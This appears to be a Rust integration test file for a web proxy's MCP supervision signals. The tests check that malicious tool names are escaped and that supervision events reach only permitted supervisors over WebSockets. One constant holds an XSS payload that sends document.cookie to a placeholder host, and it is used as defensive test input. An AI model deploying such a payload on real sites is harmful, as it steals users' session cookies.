//! Reload signals in the browser (MCP Arch §13.2, §13.5).
//!
//! A malicious upstream names a tool with markup. When a call to it waits
//! for a human, web tells the browsers. Supervisors get a type-only,
//! escaped signal; every other user gets nothing.
use crate::common::TestApp;
use serial_test::serial;
use shared::ipc::IpcChannel;
use shared::messages::Message;
use std::path::Path;
use std::sync::Arc;
use std::time::Duration;
use uuid::Uuid;
use vauban_web::ipc::ProxyMcpClient;
use vauban_web::services::broadcast::WsChannel;

const EVIL: &str = "<div/x-data/x-init=fetch('//x/'+document.cookie)>";

#[tokio::test]
#[serial]
async fn attack_a_tool_named_with_markup_never_reaches_a_browser_as_markup() {
    let app = TestApp::spawn().await;
    let (web_side, peer) = IpcChannel::pair().unwrap();
    let client = ProxyMcpClient::new(web_side.read_fd(), web_side.write_fd()).unwrap();
    std::mem::forget(web_side);
    let pump = Arc::clone(&client);
    tokio::spawn(async move { pump.process_incoming().await });
    let mut state = app.app_state.clone();
    state.proxy_mcp = Some(Arc::clone(&client));
    client.set_runtime(state.clone());

    let mut everyone = state.broadcast.subscribe(&WsChannel::Notifications).await;
    let mut supervisors = state
        .broadcast
        .subscribe(&WsChannel::AdminMcpSupervision)
        .await;

    peer.send(&Message::McpHitlPendingNotify {
        session_id: Uuid::new_v4().to_string(),
        pending_id: Uuid::new_v4().to_string(),
        tool: EVIL.into(),
        args_blake3: "00".into(),
        expires_at: (chrono::Utc::now() + chrono::Duration::hours(1)).to_rfc3339(),
        requester_user_id: Uuid::new_v4().to_string(),
        requester_api_key_id: String::new(),
        plan_contract_json: String::new(),
        plan_story_json: String::new(),
        mandate_id: String::new(),
        sealed_digest: String::new(),
        arguments_view: String::new(),
    })
    .unwrap();

    let got = tokio::time::timeout(Duration::from_secs(3), supervisors.recv())
        .await
        .expect("supervisors are told")
        .unwrap();
    assert!(got.contains("mcp_hitl_pending"), "{got}");
    assert!(
        !got.contains("x-init") && !got.contains("document.cookie"),
        "{got}"
    );
    assert_eq!(got.matches('<').count(), 2, "only the wrapper div: {got}");

    let mut leaked = Vec::new();
    while let Ok(Ok(m)) = tokio::time::timeout(Duration::from_millis(300), everyone.recv()).await {
        leaked.push(m);
    }
    assert!(
        leaked.iter().all(|m| !m.contains("mcp_hitl")),
        "the public channel carries no MCP supervision event: {leaked:?}"
    );
}

fn rs_files(dir: &Path, out: &mut Vec<std::path::PathBuf>) {
    for e in std::fs::read_dir(dir).unwrap().flatten() {
        let p = e.path();
        if p.is_dir() {
            rs_files(&p, out);
        } else if p.extension().is_some_and(|x| x == "rs") {
            out.push(p);
        }
    }
}

/// Every reload signal goes through `WsMessage::signal` (escaped), and
/// MCP supervision events go to the supervisors' channel only, which the
/// notifications socket subscribes behind `sessions:supervise`.
#[test]
fn reload_signals_are_escaped_and_mcp_events_stay_with_supervisors() {
    let src = Path::new(env!("CARGO_MANIFEST_DIR")).join("src");
    let mut files = Vec::new();
    rs_files(&src, &mut files);
    for f in files {
        let text = std::fs::read_to_string(&f).unwrap();
        let prod = text.split("#[cfg(test)]\nmod ").next().unwrap_or(&text);
        let lines: Vec<&str> = prod.lines().collect();
        for (i, l) in lines.iter().enumerate() {
            if l.contains("\"jit-notification\"") && !l.contains("id=") {
                let window = lines[i.saturating_sub(2)..=i].join("\n");
                assert!(
                    window.contains("WsMessage::signal("),
                    "{}:{}: a jit-notification must use WsMessage::signal",
                    f.display(),
                    i + 1
                );
            }
            for event in [
                "\"mcp_hitl_pending\"",
                "\"mcp_hitl_decided\"",
                "\"mcp_session_suspended\"",
            ] {
                if l.contains(event) && !l.contains("assert") {
                    let end = (i + 12).min(lines.len() - 1);
                    let window = lines[i.saturating_sub(12)..=end].join("\n");
                    assert!(
                        window.contains("WsChannel::AdminMcpSupervision"),
                        "{}:{}: {event} must go to the supervisors' channel",
                        f.display(),
                        i + 1
                    );
                }
            }
        }
    }
    let ws = std::fs::read_to_string(src.join("handlers/websocket.rs")).unwrap();
    let sub = ws
        .find("subscribe(&WsChannel::AdminMcpSupervision)")
        .expect("subscribed");
    let before = &ws[..sub];
    let gate = before.rfind("let mut mcp_supervision_rx = if supervises {");
    assert!(
        gate.is_some_and(|g| sub - g < 200),
        "subscription is behind the permission"
    );
    assert!(ws.contains(
        r#"let supervises = crate::auth::check_rbac(&state, &user, "sessions", "supervise").await;"#
    ));
}

type Socket =
    tokio_tungstenite::WebSocketStream<tokio_tungstenite::MaybeTlsStream<tokio::net::TcpStream>>;

/// Send a probe on `user`'s own channel until `socket` receives it.
async fn socket_ready(state: &vauban_web::AppState, socket: &mut Socket, user: &str) {
    use futures_util::StreamExt;
    let marker = Uuid::new_v4().to_string();
    let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
    while tokio::time::Instant::now() < deadline {
        let _ = state
            .broadcast
            .send(
                &WsChannel::UserApiKeys(user.to_string()),
                vauban_web::services::broadcast::WsMessage::signal(
                    "ws-ready",
                    &serde_json::json!({"probe": marker}),
                ),
            )
            .await;
        if let Ok(Some(Ok(m))) =
            tokio::time::timeout(Duration::from_millis(100), socket.next()).await
            && m.into_text().is_ok_and(|t| t.contains(&marker))
        {
            return;
        }
    }
    panic!("the socket never received a signal on its own channel");
}

/// Over a real `/ws/notifications` socket: a supervisor receives the MCP
/// supervision signal, a user without `sessions:supervise` does not.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
#[serial]
async fn e2e_mcp_supervision_reaches_supervisors_only_over_the_socket() {
    use futures_util::StreamExt;
    use std::net::SocketAddr;
    use tokio_tungstenite::tungstenite::client::IntoClientRequest;

    let app = TestApp::spawn().await;
    let (admin, user) = {
        let mut conn = app.get_conn().await;
        (
            crate::fixtures::create_admin_user(
                &mut conn,
                &app.auth_service,
                &crate::fixtures::unique_name("ws_sup"),
            )
            .await,
            crate::fixtures::create_test_user(
                &mut conn,
                &app.auth_service,
                &crate::fixtures::unique_name("ws_user"),
            )
            .await,
        )
    };
    let state = app.app_state.clone();
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let service = crate::common::build_test_router(state.clone())
        .into_make_service_with_connect_info::<SocketAddr>();
    tokio::spawn(async move {
        let _ = axum::serve(listener, service).await;
    });
    let open = |token: String| async move {
        let mut req = format!("ws://{addr}/ws/notifications")
            .into_client_request()
            .unwrap();
        req.headers_mut()
            .insert("cookie", format!("access_token={token}").parse().unwrap());
        let (ws, resp) = tokio_tungstenite::connect_async(req).await.unwrap();
        assert_eq!(resp.status().as_u16(), 101);
        ws
    };
    let mut sup = open(admin.token.clone()).await;
    let mut plain = open(user.token.clone()).await;
    // Prove each socket is subscribed before the event: each receives a
    // signal meant for it, on its user's own channel. A socket forwards
    // only once every channel it may hold is subscribed, so from then on
    // the plain user's socket would carry the supervision channel if it
    // ever could.
    socket_ready(&state, &mut sup, &admin.user.uuid.to_string()).await;
    socket_ready(&state, &mut plain, &user.user.uuid.to_string()).await;

    state
        .broadcast
        .send(
            &WsChannel::AdminMcpSupervision,
            vauban_web::services::broadcast::WsMessage::signal(
                "jit-notification",
                &serde_json::json!({"type": "mcp_hitl_pending"}),
            ),
        )
        .await
        .unwrap();

    let mut got = None;
    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    while got.is_none() && tokio::time::Instant::now() < deadline {
        if let Ok(Some(Ok(m))) = tokio::time::timeout(Duration::from_millis(200), sup.next()).await
            && let Ok(t) = m.into_text()
            && t.contains("mcp_hitl_pending")
        {
            got = Some(t.to_string());
        }
    }
    assert!(got.is_some(), "the supervisor's socket carries the signal");

    let mut leaked = false;
    let deadline = tokio::time::Instant::now() + Duration::from_millis(800);
    while tokio::time::Instant::now() < deadline {
        if let Ok(Some(Ok(m))) =
            tokio::time::timeout(Duration::from_millis(100), plain.next()).await
            && m.into_text().is_ok_and(|t| t.contains("mcp_hitl"))
        {
            leaked = true;
        }
    }
    assert!(
        !leaked,
        "a user without sessions:supervise receives nothing"
    );
}
